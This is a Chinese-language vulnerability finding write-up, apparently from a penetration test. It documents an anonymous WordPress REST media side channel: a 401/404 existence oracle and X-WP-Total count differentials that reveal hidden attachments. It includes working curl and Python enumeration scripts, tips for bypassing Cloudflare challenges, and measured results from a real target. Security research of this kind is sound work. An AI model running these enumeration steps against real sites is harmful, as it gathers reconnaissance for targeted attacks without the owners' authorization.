# WordPress /wp-json/wp/v2/media 匿名附件存在性 oracle + 隐藏附件数量差分

## 一句话

WordPress 核心 REST 的媒体端点对匿名用户同时暴露两个侧信道：**单条 `/wp-json/wp/v2/media/{id}` 的 401（存在但无权读）vs 404（不存在）二态 oracle**，以及**集合端点按 `mime_type` 的 `X-WP-Total` 与全量分页实际可见条数之差**，可直接算出站点上隐藏（挂在草稿/私有/非公开父对象下）的附件总数；配合 `?parent={id}` 的 `X-WP-Total: N` + 空 body，可匿名读出任意非公开父对象挂载了几个附件。仅泄露**存在性与计数**，读不出任何隐藏附件的字段/正文/URL。

## 前置条件

- 目标为 WordPress，且 `/wp-json/wp/v2/media` 允许匿名 GET（默认配置即如此；被安全插件/防火墙整体封掉时本法不成立）。
- 零凭据：不需要 Cookie / nonce / Authorization。
- **必须能拿到干净的 REST JSON 窗口**：`curl --noproxy '*'`（或 requests `trust_env=False`）直连源站；站点在 Cloudflare 后面时，经代理/被风控的出口会被返回 `Just a moment...` 挑战页，把 401/404 全污染成 403 —— 这是本类目标最大假阴性来源。UA 用桌面浏览器串。
- 单线程、0.25–0.5s 间隔即可，无需并发。

## 复现步骤

```bash
T=https://<target>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
C=(--noproxy '*' -sk -m 30 -A "$UA")
```

### 0) 基线自证（必做）

```bash
curl "${C[@]}" -o /dev/null -w '%{http_code} %{size_download}\n' "$T/wp-json/wp/v2/media?per_page=1&_fields=id"
```

期望 200 + 小 JSON。若 403 且体积是几 KB 的 HTML → 命中 Cloudflare 挑战页，换出口，**所有阴性结论作废**。

### 1) 单条附件三态 oracle

```bash
for id in <公开附件id> <疑似隐藏id> <不存在的id>; do
  printf '%-8s ' "$id"
  curl "${C[@]}" -w ' [http=%{http_code}]\n' "$T/wp-json/wp/v2/media/$id" | head -c 120; echo
done
```

判据表（必须比 `code` 字段，不能只比长度）：

| 响应 | 含义 |
|---|---|
| `200` + 附件 JSON（含 `id/date/guid/slug/status:"inherit"` 等） | 公开附件（正控） |
| `401` + `{"code":"rest_forbidden","message":"Sorry, you are not allowed to do that.","data":{"status":401}}`（约 98B） | **附件存在，但当前匿名用户无权读取**（挂在非公开父对象/私有状态） |
| `404` + `{"code":"rest_post_invalid_id","message":"Invalid post ID.","data":{"status":404}}`（约 82B） | 不存在（阴性对照） |

要点：**同一 URL 形态、只换 ID** 才能证明是 oracle 而不是路由/权限整体异常。至少取 10+ 个随机不存在 ID 做阴性对照（应全 404 同形），并取该 ID 的左右邻号验证 401 不是邻域特例（实测某站 `17737/17741` 为 200 公开、`17736/17738/17742` 为 404、仅 `17739` 为 401 —— 正是「存在但无权读」的孤例）。

隐蔽性提示：隐藏附件的 ID 往往就是从公开 JSON 里漏出来的（如公开变体数据中的 `images[0].id` 指向非公开商品的卡片图），不一定要靠盲扫。

### 2) 隐藏附件数量差分（按 mime）

```bash
for mime in image/jpeg image/png image/webp image/gif text/plain; do
  m=${mime/\//%2F}
  # 2a 拿 X-WP-Total 与 X-WP-TotalPages
  curl "${C[@]}" -D- -o /dev/null "$T/wp-json/wp/v2/media?mime_type=$m&per_page=1&_fields=id" \
    | grep -i -E '^(HTTP|x-wp-total)'
  # 2b 翻到 totalpages 为止，去重计数实际可见条数
  python3 - "$T" "$m" <<'EOF'
import sys,subprocess,json
T,m=sys.argv[1],sys.argv[2]
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
def get(u):
    p=subprocess.run(['curl','-sk','-m','40','--noproxy','*','-A',UA,'-D','/tmp/h','-o','/tmp/b','-w','%{http_code}',u],capture_output=True,text=True)
    hdr=open('/tmp/h','rb').read().decode('latin-1'); tot=tp=None
    for l in hdr.splitlines():
        if l.lower().startswith('x-wp-total:'): tot=int(l.split(':',1)[1])
        if l.lower().startswith('x-wp-totalpages:'): tp=int(l.split(':',1)[1])
    try: d=json.loads(open('/tmp/b','rb').read())
    except Exception: d=None
    return p.stdout.strip(),tot,tp,d
ids=set(); tot=tp=None; page=1
while True:
    code,t,pages,d=get(f"{T}/wp-json/wp/v2/media?mime_type={m}&per_page=100&page={page}&orderby=id&order=asc&_fields=id")
    if tot is None: tot,tp=t,pages
    if not isinstance(d,list): print('non-list',page,code); break
    ids.update(x['id'] for x in d if isinstance(x,dict))
    if page>=tp: break
    page+=1
print('mime',m,'X-WP-Total',tot,'visible',len(ids),'hidden',tot-len(ids))
EOF
done
```

判据：`X-WP-Total` 是**未按当前用户可见性过滤的 SQL 计数**，而实际分页返回的条目会被 `post_status` 过滤，两者之差即隐藏附件数。

实测样例（一例）：`image/jpeg` 1084 vs 999 = 85；`image/png` 1618 vs 1605 = 13；`image/webp` 412 vs 355 = 57 → 合计约 155 条隐藏附件，全部为图片类；`image/gif` 2/2、`text/plain` 25/25 无隐藏（说明不存在隐藏的「码表/文本密钥」附件）。

**关键坑**：必须翻到 `X-WP-TotalPages` 指定的最后一页，不要「本页不足 per_page 就 break」—— 实测中途会返回 39/99 条之类的短页（服务端过滤导致），提前 break 会把可见数算小、隐藏数虚高（本次第一轮就因此得到 145/1419/327 的错误读数）。

### 3) 非公开父对象的附件计数（200 + 空 body + X-WP-Total）

```bash
for pid in 194 21419 21431 999999; do
  printf 'parent=%-8s ' "$pid"
  curl "${C[@]}" -D- "$T/wp-json/wp/v2/media?parent=$pid&per_page=1&_fields=id" \
    | grep -i -E '^(HTTP|x-wp-total)|\[\]'
done
```

判据：HTTP **200**、body 为 `[]`（2B），但响应头 `X-WP-Total: N` 给出该父对象的附件总数。对照三点：

- `N=1` 的父 ID 必先确认其本身非公开：`GET /wp-json/wp/v2/product/{pid}` → `401 rest_forbidden`（产品自定义 post type 时）；若是 `post`/`page` 则换 `/wp/v2/posts/{id}`、`/wp/v2/pages/{id}`。
- 不存在的父 ID → `X-WP-Total: 0`（阴性对照）。
- 实测 20 个非公开父各 1 个附件、2 个为 0，合计与差分口径自洽。

### 4) 参数面边界（排假阳性，必做）

```bash
# 非公开状态不可枚举
curl "${C[@]}" "$T/wp-json/wp/v2/media?status=any&per_page=1&_fields=id"
#   -> 400 {"code":"rest_invalid_param", ..., "params":{"status":"Status is forbidden."}, "details":{"status":{"code":"rest_forbidden_status"}}}

# 只有 parent 生效，以下别名均被 WP 忽略（X-WP-Total 恒等于全站总量）
for p in post_parent=194 uploaded_to=194 parent__in=194 post=194; do
  curl "${C[@]}" -D- -o /dev/null "$T/wp-json/wp/v2/media?$p&per_page=1&_fields=id" | grep -i '^x-wp-total'
done

# 某些 mime 过滤被路由忽略（返回全站总量），属无效读数，不要当隐藏数
curl "${C[@]}" -D- -o /dev/null "$T/wp-json/wp/v2/media?mime_type=image%2Fsvg%2Bxml&per_page=1&_fields=id" | grep -i '^x-wp-total'
```

意义：`status` 被封 + 只有 `parent` 生效，说明本条拿到的是**计数侧信道**，不是「该站允许匿名列非公开媒体」（若站点允许 `status=any|draft|private` 直接列举，则直接读条目，本条无增量价值）。

## 判据汇总（成立需同时满足）

1. 同一 `/wp/v2/media/{id}` 形态下 401 `rest_forbidden` 与 404 `rest_post_invalid_id` 可稳定区分，且 404 阴性样本 ≥10 个同形。
2. `?mime_type=X` 的 `X-WP-Total` 与该 mime 全量分页去重后的实际可见条数存在稳定正差，且重复抓取数值可复现（±0）。
3. `?parent={非公开父 id}` 返回 200 + `[]` + `X-WP-Total: N`（N≥1），而 `parent=999999` 返回 0。
4. `status=any` 被 `rest_forbidden_status` 拒绝（排除「本来就能列非公开媒体」）。
5. 隐藏附件的单条请求仍 401（证明只泄露存在性/计数，不泄露内容）。

## 失败时的常见原因

- **全 403 / `Just a moment...` / `Attention Required`**：走了代理或出口被 Cloudflare 风控。改 `--noproxy '*'` 直连，或先跑 `/wp-links-opml.php`（期望 200 + ~186B）自证出口干净。
- **`rest_no_route`**：该站禁用 REST / 安全插件摘了 media 路由；试 `/?rest_route=/wp/v2/media/{id}` 形态，或看 `/wp-json/` 的 `namespaces` 里是否还有 `wp/v2`。
- **401 与 404 字节数相同**：不要用长度判据，解析 JSON 的 `code` 字段。
- **`X-WP-Total` 与可见数完全一致**：该站没有不可见附件，或插件把计数也过滤了 —— 本条不成立（负结论）。
- **某 mime 的 `X-WP-Total` 恒等于全站总量**：该 mime 过滤被路由忽略（如 `image/svg+xml`），是无效读数，换其它 mime。
- **页码翻不满/中途短页**：按 `X-WP-TotalPages` 翻到底，勿用「短页即结束」。
- **有隐藏数但越权读条目仍 401**：这是预期行为，不要据此认为 oracle 无效；也不要尝试用 `parent=` 反查具体附件（只会得到计数）。

## 影响与边界（不要夸大）

- **可直接达成**：零凭据枚举「某附件 ID 是否存在」；按 mime 算出隐藏附件总量（本例约 155）；逐项确认任意非公开父对象挂载的附件数量（可反推未上架商品是否有素材、有多少）。
- **不能直接达成**：读出隐藏附件的任何字段、正文、URL、文件名（单条稳定 401，`parent=` 只给计数不给条目）。与订单、支付、兑换码、交付文件均无交集 —— 定 **low**。
- 之所以仍值得记录：这是 WordPress 默认行为在被 Cloudflare 挡住常规枚举后少数仍可用的**匿名侧信道**，可用来确认「某个非公开对象是不是真的存在 / 有没有素材」，为后续定向攻击提供 ID 与规模情报。

## 证伪条件

- `/wp/v2/media/{隐藏id}` 与 `/wp/v2/media/{不存在id}` 返回同一状态码与同一 `code`（无法二态区分）；
- 或 `?parent={非公开父id}` 的 `X-WP-Total` 与该父实际附件数不符（为 0 或明显大于实际）；
- 或按 mime 的 `X-WP-Total` 与全量分页可见条数一致（无差值）；
- 或 `status=any` 可直接列举非公开媒体（说明计数侧信道不是唯一通道，本条无增量价值）。

任一条成立则该目标上本条不成立。本靶标实测四条均按上述数值复现（401/404 稳定、mime 差 85+13+57、20 个非公开父各 1、status=any 被拒）。

## 本靶标实测计数（2026-11-10 复测，task#188 / finding 1489）

- 全站 media `X-WP-Total` = 3280；按 mime 抓全量去重可见 3125 条（原始 finding 口径）。
- 隐藏附件：image/jpeg 85 + image/png 13 + image/webp 57 = **约 155**；image/gif 0、text/plain 0。
- `?parent=` 20 个非公开父商品各挂 1 个附件；21419、21431 为 0；`parent=999999` 为 0。
- 单条样本：17150 → 200（date 2020-09-21）；20700 → 200（date 2024-01-29）；17739 / 20900 → 401；17740 及 15 个抽样不存在 ID → 404。